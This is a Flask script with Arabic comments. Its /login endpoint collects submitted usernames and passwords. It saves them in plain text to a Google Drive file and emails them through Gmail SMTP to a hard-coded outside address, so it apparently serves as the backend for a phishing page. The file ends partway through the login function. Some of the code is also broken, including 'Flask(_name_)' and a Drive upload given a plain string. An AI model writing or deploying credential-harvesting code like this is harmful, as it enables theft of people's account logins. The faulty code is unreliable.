from flask import Flask, request
from googleapiclient.discovery import build
from google.oauth2 import service_account
import smtplib

app = Flask(_name_)

# إعداد Google Drive API
SCOPES = ['https://www.googleapis.com/auth/drive.file']
SERVICE_ACCOUNT_FILE = 'service_account.json'  # ملف الخدمة الذي يتم تحميله من Google Cloud Console

credentials = service_account.Credentials.from_service_account_file(
    SERVICE_ACCOUNT_FILE, scopes=SCOPES)

drive_service = build('drive', 'v3', credentials=credentials)

# وظيفة لحفظ تسجيل الدخول على Google Drive
def save_to_drive(username, password):
    file_metadata = {'name': 'login_records.txt'}
    media_body = f"Username: {username}, Password: {password}\n"
    file = drive_service.files().create(body=file_metadata, media_body=media_body).execute()
    return file

# إرسال بريد إلكتروني
def send_email(username, password):
    sender_email = "your_email@gmail.com"
    sender_password = "your_password"
    recipient_email = "riham1061989@gmail.com"
    subject = "New Login Attempt"
    message = f"Subject: {subject}\n\nUsername: {username}\nPassword: {password}"

    with smtplib.SMTP("smtp.gmail.com", 587) as server:
        server.starttls()
        server.login(sender_email, sender_password)
        server.sendmail(sender_email, recipient_email, message)

@app.route('/login', methods=['POST'])
def login():
    username = request.form['username']
    password = request.form['password']
    
    # حفظ البيانات على Google Drive
    save_to_drive(username, password)
    
    # إرسال بريد إلكتروني